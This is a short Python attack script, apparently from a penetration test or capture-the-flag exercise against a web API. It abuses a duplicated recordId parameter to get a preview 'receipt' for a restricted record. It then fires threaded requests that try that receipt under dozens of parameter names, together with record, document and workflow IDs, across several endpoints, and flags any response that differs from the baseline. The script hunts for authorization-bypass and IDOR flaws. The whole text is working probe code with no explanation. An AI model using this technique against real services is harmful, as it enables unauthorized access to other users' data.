from lib import *
import itertools,concurrent.futures as cf
s=sess()
s.mount('http://',requests.adapters.HTTPAdapter(pool_maxsize=10))
R=req(s,'GET','/api/partners/atlas/preview?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
eps=['/api/records','/api/documents','/api/workflows','/api/activity','/api/overview','/api/session','/healthz']
refs={e:req(s,'GET',e).text for e in eps}
ids={'rec-eclipse-772':['recordId','record','id','record_id','rid'],'DOC-4301':['documentId','document','id','doc','docId','document_id'],'WF-2407':['workflowId','workflow','id']}
rk=['receipt','previewReceipt','preview_receipt','token','ticket','receiptToken','receipt_token','access','grant','approval','approvalId','auth','renderReceipt','key','preview']
jobs=[]
for e in eps:
  for v,ks in ids.items():
    for k in ks:
      for r in rk: jobs.append((e,{k:v,r:R}))
  for r in rk: jobs.append((e,{r:R,'render':'1'}))
def f(j):
    e,p=j
    r=req(s,'GET',e,params=p)
    if r.text!=refs[e]: return (e,p,r.status_code,r.text[:300])
with cf.ThreadPoolExecutor(8) as ex:
    for x in ex.map(f,jobs):
        if x: print(x,flush=True)
print('done',len(jobs))
